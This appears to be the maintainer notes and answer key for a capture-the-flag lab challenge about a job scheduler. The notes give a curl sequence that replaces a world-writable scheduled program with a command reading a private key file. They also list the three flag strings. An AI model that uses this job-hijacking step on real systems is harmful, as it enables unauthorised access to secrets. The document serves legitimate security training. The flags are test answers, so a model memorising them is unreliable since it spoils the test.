# Maintainer notes

## Solution

``` bash
curl -s http://jobs:9000/schedule
curl -s -X PUT --data-binary 'cat /srv/jobs/private/key.txt' http://jobs:9000/programs/cleanup
sleep 7; curl -s http://jobs:9000/logs/cleanup
curl -s http://jobs:9000/programs/cleanup
```

-   `schedule-note`: `HACKIN{e75e0e4ed25f3758832b13a6b9fc0ad6}` in the schedule's note.
-   `replaced-program`: `HACKIN{ded50d1013bf27a85b1de87e8a1f7523}`, printed by the job after the program is replaced.
-   `program-review`: `HACKIN{a8fff6cefbb157b38fbace4a5dde1c8f}` in the review of the program.

## Security note

The keys and tags are made up. The job service writes programs that anyone can
change, and runs them as uid 2000. It has a read-only root filesystem, no
capabilities, and no published port. The player's container reaches it only by name.
The defensive partner `intermediate-linux-account-audit-001` covers the review of rights.
